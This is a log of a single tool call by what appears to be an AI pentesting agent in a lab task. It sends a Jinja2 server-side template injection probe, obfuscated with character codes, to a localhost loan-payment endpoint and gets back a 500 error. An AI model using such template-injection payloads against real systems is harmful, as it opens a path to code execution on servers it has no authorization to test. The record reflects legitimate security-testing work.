# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6
- **Identifier**: probe3_extends_nonexistent_tem
- **Call ID**: 3JDKB25oG7Sd7AZhGlJE8VG7Paj

## Parameters

Parameter generation took **6.82s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "probe3_extends_nonexistent_template_contrast",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%extends 'nonexistxyz' ~ ('%c' % 46) ~ 'html'%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "redirect-times": 0,
    "show-request": "no",
    "timeout": 10
  },
  "call_expectations": "~3s; if also 500 then extends always fails regardless of template existence (syntax constraint in render_template_string context); if different error then home.html exists and extends was actually processed"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%extends 'nonexistxyz' ~ ('%c' % 46) ~ 'html'%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (370 bytes):
GET /total_loan_payments?principal=%7B%25extends+%27nonexistxyz%27+~+%28%27%25c%27+%25+46%29+~+%27html%27%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 109ns, connect: 170.815µs, server: 11.006512ms, total: 11.688139ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-1411619221.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 05:14:30 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
